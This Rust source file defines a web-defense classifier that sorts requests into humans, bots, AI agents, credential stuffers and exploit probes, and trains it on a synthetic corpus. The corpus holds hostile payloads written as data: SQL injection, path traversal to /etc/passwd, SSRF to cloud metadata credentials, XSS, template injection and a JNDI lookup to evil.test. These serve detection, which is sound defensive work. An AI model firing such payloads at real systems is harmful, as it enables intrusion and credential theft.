//! Built-in calibrated **Klarion Web Defense v1** System-1 classifier preset.
//!
//! Provides a batteries-included, strongly-typed web request classifier for
//! Klarion Guard deployments covering human browsers, benign bots, autonomous
//! AI agents, credential stuffers, exploit probes, and `kg_canary_*` replay.

use std::sync::OnceLock;

use crate::define_choice;
use crate::features::{RequestView, SignalFrame};
use crate::model::{EvalScratch, ReflexEngine};
use crate::primitives::{CascadeTier, DecisionFrame, NoulAnswer, ScoreAnswer, TypedChoice};
use crate::schema::Schema;
use crate::train::{train_reflex, HeadTarget, SplitMix64, TrainConfig, TrainingSample};

define_choice! {
    /// Primary traffic classification produced by [`KlarionWebGuard`].
    pub enum TrafficKind {
        Human,
        BenignBot,
        AiAgent,
        CredentialStuffer,
        ExploitProbe,
    }
}

/// High-level enforcement action derived from calibrated Klarion Reflex heads.
#[repr(u8)]
#[derive(Clone, Copy, Debug, Eq, PartialEq)]
pub enum EnforcementAction {
    /// Allow request through with zero friction.
    Allow = 0,
    /// Issue lightweight proof-of-work / WebAuthn / MFA step-up challenge.
    Challenge = 1,
    /// Route autonomous agent or canary thief into a polymorphic honeypot / tarpit.
    Honeypot = 2,
    /// Immediately reject the request at the edge.
    Block = 3,
}

/// Strongly-typed verdict returned by [`KlarionWebGuard::classify`].
#[derive(Clone, Copy, Debug)]
pub struct WebVerdict {
    /// 5-way calibrated traffic classification (`Choice<5>`).
    pub traffic: TypedChoice<TrafficKind, 5>,
    /// 5-level ordinal threat severity (`0 = benign` .. `4 = critical`).
    pub threat: ScoreAnswer<5>,
    /// Binary `Noul`: calibrated probability of `kg_canary_*` honeytoken replay.
    pub is_canary_replay: NoulAnswer,
    /// Binary `Noul`: calibrated probability that step-up verification is warranted.
    pub needs_step_up: NoulAnswer,
    /// Recommended edge enforcement action.
    pub action: EnforcementAction,
    /// Which cascade tier produced this decision.
    pub tier: CascadeTier,
    /// True when calibrated confidence falls below the System-2 escalation bar.
    pub needs_escalation: bool,
    /// Deterministic JA4H-style request fingerprint.
    pub ja4h_hash: u64,
    /// Fast reflex telemetry bitmask.
    pub fast_flags: u32,
}

static DEFAULT_ENGINE: OnceLock<ReflexEngine> = OnceLock::new();

/// High-level typed wrapper around Klarion's calibrated web-defense schema.
#[derive(Clone, Debug)]
pub struct KlarionWebGuard {
    engine: ReflexEngine,
}

impl Default for KlarionWebGuard {
    fn default() -> Self {
        Self::new()
    }
}

impl KlarionWebGuard {
    /// Returns a handle backed by the calibrated `klarion-web-v1` preset engine.
    pub fn new() -> Self {
        Self {
            engine: default_klarion_engine().clone(),
        }
    }

    /// Wrap a custom or `.kref`-loaded [`ReflexEngine`] that matches the `klarion-web-v1` schema.
    pub fn from_engine(engine: ReflexEngine) -> Result<Self, &'static str> {
        let expected = klarion_web_schema();
        if engine.schema().fingerprint != expected.fingerprint {
            return Err("engine schema does not match klarion-web-v1");
        }
        Ok(Self { engine })
    }

    #[inline]
    pub fn engine(&self) -> &ReflexEngine {
        &self.engine
    }

    /// Classify a [`RequestView`] into a strongly-typed [`WebVerdict`] with zero heap allocations.
    #[inline]
    pub fn classify(&self, req: &RequestView<'_>) -> WebVerdict {
        let mut scratch = EvalScratch::default();
        self.classify_with_scratch(req, &mut scratch)
    }

    /// Classify reusing a caller-owned [`EvalScratch`] buffer.
    #[inline]
    pub fn classify_with_scratch(
        &self,
        req: &RequestView<'_>,
        scratch: &mut EvalScratch,
    ) -> WebVerdict {
        let mut frame = DecisionFrame::default();
        self.engine.classify_into(req, scratch, &mut frame);
        decode_web_verdict(&frame)
    }

    /// Classify a pre-extracted [`SignalFrame`] directly (zero HTTP scanning overhead).
    #[inline]
    pub fn classify_frame_with_scratch(
        &self,
        signal: &SignalFrame,
        scratch: &mut EvalScratch,
    ) -> WebVerdict {
        let mut frame = DecisionFrame::default();
        self.engine
            .classify_frame_into(signal, scratch, &mut frame);
        decode_web_verdict(&frame)
    }
}

/// Returns the canonical `klarion-web-v1` multi-head schema.
pub fn klarion_web_schema() -> Schema {
    Schema::builder("klarion-web-v1")
        .choice(
            "traffic",
            &[
                "human",
                "benign_bot",
                "ai_agent",
                "credential_stuffer",
                "exploit_probe",
            ],
        )
        .score("threat", &["benign", "low", "elevated", "high", "critical"])
        .noul("is_canary_replay", 0.50)
        .noul("needs_step_up", 0.55)
        .build()
        .expect("klarion-web-v1 schema is valid")
}

/// Access the lazily initialized, calibrated default `klarion-web-v1` [`ReflexEngine`].
pub fn default_klarion_engine() -> &'static ReflexEngine {
    DEFAULT_ENGINE.get_or_init(build_klarion_web_v1_engine)
}

#[inline]
pub fn decode_web_verdict(frame: &DecisionFrame) -> WebVerdict {
    let traffic = frame.heads[0]
        .into_typed_choice::<TrafficKind, 5>()
        .expect("head 0 is TrafficKind");
    let threat = frame.heads[1]
        .into_score::<5>()
        .expect("head 1 is Score<5>");
    let is_canary_replay = frame.heads[2].as_noul().expect("head 2 is Noul");
    let needs_step_up = frame.heads[3].as_noul().expect("head 3 is Noul");

    let action = if is_canary_replay.triggered() {
        EnforcementAction::Honeypot
    } else if traffic.choice == TrafficKind::ExploitProbe && threat.expected >= 2.6 {
        EnforcementAction::Block
    } else if traffic.choice == TrafficKind::AiAgent && threat.expected >= 2.0 {
        EnforcementAction::Honeypot
    } else if traffic.choice == TrafficKind::CredentialStuffer || needs_step_up.triggered() {
        EnforcementAction::Challenge
    } else {
        EnforcementAction::Allow
    };

    WebVerdict {
        traffic,
        threat,
        is_canary_replay,
        needs_step_up,
        action,
        tier: frame.tier,
        needs_escalation: frame.needs_escalation,
        ja4h_hash: frame.ja4h_hash,
        fast_flags: frame.fast_flags,
    }
}

/// Deterministic corpus generator + calibrated training for `klarion-web-v1`.
fn build_klarion_web_v1_engine() -> ReflexEngine {
    let schema = klarion_web_schema();
    let mut rng = SplitMix64::new(0x5245_464C_4558_2026);
    let train_data = generate_synthetic_corpus(&mut rng, 420);
    let val_data = generate_synthetic_corpus(&mut rng, 140);

    let cfg = TrainConfig {
        hidden_dim: 32,
        epochs: 55,
        learning_rate: 0.04,
        l2_decay: 4e-4,
        seed: 0x4B4C_4152_494F_4E56,
        enable_tier0: true,
        tier0_exit_confidence: 0.94,
        escalation_threshold: 0.45,
    };

    let (engine, _report) = train_reflex(schema, &train_data, &val_data, &cfg)
        .expect("klarion-web-v1 training succeeds");
    engine
}

fn generate_synthetic_corpus(rng: &mut SplitMix64, count: usize) -> Vec<TrainingSample> {
    const HUMAN_PATHS: &[&str] = &[
        "/",
        "/dashboard",
        "/api/v1/profile",
        "/api/v1/projects?page=2&limit=20",
        "/pricing",
        "/docs/getting-started",
        "/settings/billing",
        "/api/v1/notifications",
    ];
    const HUMAN_UAS: &[&str] = &[
        "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36",
        "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:132.0) Gecko/20100101 Firefox/132.0",
        "Mozilla/5.0 (iPhone; CPU iPhone OS 18_1 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/18.1 Mobile/15E148 Safari/604.1",
    ];
    const BOT_PATHS: &[&str] = &[
        "/robots.txt",
        "/sitemap.xml",
        "/pricing",
        "/blog/release-notes",
        "/webhooks/stripe",
        "/healthz",
    ];
    const BOT_UAS: &[&str] = &[
        "Mozilla/5.0 (compatible; Googlebot/2.1; +http://www.google.com/bot.html)",
        "Mozilla/5.0 (compatible; bingbot/2.0; +http://www.bing.com/bingbot.htm)",
        "Stripe/1.0 (+https://stripe.com/docs/webhooks)",
        "GitHub-Hookshot/760256b",
    ];
    const AI_PATHS: &[&str] = &[
        "/api/v1/admin/export",
        "/api/v1/users?limit=5000",
        "/api/v1/keys",
        "/.well-known/openapi.json",
        "/graphql",
        "/api/internal/config",
        "/agent.md",
    ];
    const AI_UAS: &[&str] = &[
        "python-httpx/0.27.2",
        "Claude-Web-Agent/1.0 (+https://anthropic.com)",
        "OpenAI-Operator/2.0 browser-use",
        "Mozilla/5.0 HeadlessChrome/130.0 Playwright/1.48",
        "LangChain-Autonomous-Pentest/0.3",
        "mcp-client/1.1 aiohttp/3.10",
    ];
    const AUTH_PATHS: &[&str] = &[
        "/api/auth/login",
        "/login",
        "/oauth/token",
        "/api/v1/signin",
        "/session/create",
    ];
    const EXPLOIT_PATHS: &[&str] = &[
        "/api/v1/users?id=1%20UNION%20SELECT%20password%20FROM%20users--",
        "/api/fetch?url=http://169.254.169.254/latest/meta-data/iam/security-credentials/",
        "/download?file=../../../../etc/passwd",
        "/api/v1/profile?name=<script>alert(1)</script>",
        "/api/v1/render?tpl={{7*7}}",
        "/api/v1/items?id=%27%20OR%201%3D1--",
    ];
    const EXPLOIT_BODIES: &[&[u8]] = &[
        br#"{"__proto__":{"isAdmin":true}}"#,
        br#"{"query":"SELECT * FROM information_schema.tables"}"#,
        br#"{"webhook":"http://169.254.169.254/latest/meta-data/"}"#,
        br#"{"token":"${jndi:ldap://evil.test/a}"}"#,
        b"id=1' OR '1'='1; SELECT pg_sleep(5)--",
    ];

    let mut samples = Vec::with_capacity(count);

    for i in 0..count {
        let bucket = i % 6;
        let pick = |len: usize, r: &mut SplitMix64| (r.next_u64() as usize) % len;

        match bucket {
            // 0: Normal human browser traffic
            0 => {
                let path = HUMAN_PATHS[pick(HUMAN_PATHS.len(), rng)];
                let ua = HUMAN_UAS[pick(HUMAN_UAS.len(), rng)];
                let is_post = (rng.next_u64() % 4) == 0;
                let mut req = if is_post {
                    RequestView::post(path).with_body(br#"{"theme":"dark","tz":"UTC"}"#)
                } else {
                    RequestView::get(path)
                }
                .with_http_version(20)
                .header("User-Agent", ua)
                .header("Accept-Language", "en-US,en;q=0.9")
                .header("Accept-Encoding", "gzip, deflate, br, zstd")
                .header("Sec-Fetch-Site", "same-origin")
                .header("Sec-Fetch-Mode", "cors")
                .header("Sec-Ch-Ua", "\"Chromium\";v=\"131\"")
                .header("Cookie", "sid=a8f93c10d2b4e11f")
                .with_verified_identity((rng.next_u64() % 2) == 0)
                .with_burst_rpm((rng.next_u64() % 18) as u32);
                if (rng.next_u64() % 2) == 0 {
                    req = req.header("Referer", "https://app.klarion.sh/dashboard");
                }
                samples.push(TrainingSample::from_request(
                    &req,
                    vec![
                        HeadTarget::Choice(TrafficKind::Human.to_index()),
                        HeadTarget::Score(0),
                        HeadTarget::Noul(0.0),
                        HeadTarget::Noul(0.0),
                    ],
                ));
            }
            // 1: Benign crawler / webhook bot
            1 => {
                let path = BOT_PATHS[pick(BOT_PATHS.len(), rng)];
                let ua = BOT_UAS[pick(BOT_UAS.len(), rng)];
                let req = RequestView::get(path)
                    .with_http_version(20)
                    .header("User-Agent", ua)
                    .header("Accept-Encoding", "gzip")
                    .header("Accept", "*/*")
                    .with_burst_rpm((rng.next_u64() % 25) as u32);
                samples.push(TrainingSample::from_request(
                    &req,
                    vec![
                        HeadTarget::Choice(TrafficKind::BenignBot.to_index()),
                        HeadTarget::Score(1),
                        HeadTarget::Noul(0.0),
                        HeadTarget::Noul(0.0),
                    ],
                ));
            }
            // 2: Autonomous AI pentest / scraping agent
            2 => {
                let path = AI_PATHS[pick(AI_PATHS.len(), rng)];
                let ua = AI_UAS[pick(AI_UAS.len(), rng)];
                let with_canary = (rng.next_u64() % 4) == 0;
                let mut req = RequestView::get(path)
                    .with_http_version(11)
                    .header("User-Agent", ua)
                    .header("Accept", "application/json")
                    .with_burst_rpm(60 + (rng.next_u64() % 180) as u32);
                if with_canary {
                    req = req.header("Authorization", "Bearer kg_canary_9f2a88c1e7b0");
                }
                samples.push(TrainingSample::from_request(
                    &req,
                    vec![
                        HeadTarget::Choice(TrafficKind::AiAgent.to_index()),
                        HeadTarget::Score(if with_canary { 4 } else { 3 }),
                        HeadTarget::Noul(if with_canary { 1.0 } else { 0.0 }),
                        HeadTarget::Noul(1.0),
                    ],
                ));
            }
            // 3: Credential stuffing fleet
            3 => {
                let path = AUTH_PATHS[pick(AUTH_PATHS.len(), rng)];
                let ua = if (rng.next_u64() % 2) == 0 {
                    "python-requests/2.32.3"
                } else {
                    "Go-http-client/1.1"
                };
                let req = RequestView::post(path)
                    .with_http_version(11)
                    .header("User-Agent", ua)
                    .header("Content-Type", "application/json")
                    .header("X-Forwarded-For", "198.51.100.4, 203.0.113.9, 10.0.0.1")
                    .with_body(br#"{"email":"admin@example.com","password":"Password123!"}"#)
                    .with_burst_rpm(220 + (rng.next_u64() % 600) as u32);
                samples.push(TrainingSample::from_request(
                    &req,
                    vec![
                        HeadTarget::Choice(TrafficKind::CredentialStuffer.to_index()),
                        HeadTarget::Score(3),
                        HeadTarget::Noul(0.0),
                        HeadTarget::Noul(1.0),
                    ],
                ));
            }
            // 4: Active exploit probe (SQLi / SSRF / Prototype Pollution / LFI / XSS / Smuggling)
            4 => {
                let path = EXPLOIT_PATHS[pick(EXPLOIT_PATHS.len(), rng)];
                let body = EXPLOIT_BODIES[pick(EXPLOIT_BODIES.len(), rng)];
                let use_body = (rng.next_u64() % 2) == 0;
                let smuggle = (rng.next_u64() % 4) == 0;
                let mut req = if use_body {
                    RequestView::post("/api/v1/search").with_body(body)
                } else {
                    RequestView::get(path)
                }
                .with_http_version(11)
                .header("User-Agent", "sqlmap/1.8.4#stable")
                .header("Accept", "*/*")
                .with_burst_rpm(80 + (rng.next_u64() % 300) as u32);
                if smuggle {
                    req = req.header("X-HTTP-Method-Override", "DELETE");
                }
                samples.push(TrainingSample::from_request(
                    &req,
                    vec![
                        HeadTarget::Choice(TrafficKind::ExploitProbe.to_index()),
                        HeadTarget::Score(4),
                        HeadTarget::Noul(0.0),
                        HeadTarget::Noul(1.0),
                    ],
                ));
            }
            // 5: Canary token replay with spoofed browser UA (hard adversarial case)
            _ => {
                let path = HUMAN_PATHS[pick(HUMAN_PATHS.len(), rng)];
                let ua = HUMAN_UAS[pick(HUMAN_UAS.len(), rng)];
                let req = RequestView::get(path)
                    .with_http_version(20)
                    .header("User-Agent", ua)
                    .header("Authorization", "Bearer kg_canary_7d1c44b2a9e0")
                    .header("Accept", "application/json")
                    .with_burst_rpm(45 + (rng.next_u64() % 120) as u32);
                samples.push(TrainingSample::from_request(
                    &req,
                    vec![
                        HeadTarget::Choice(TrafficKind::AiAgent.to_index()),
                        HeadTarget::Score(4),
                        HeadTarget::Noul(1.0),
                        HeadTarget::Noul(1.0),
                    ],
                ));
            }
        }
    }

    samples
}
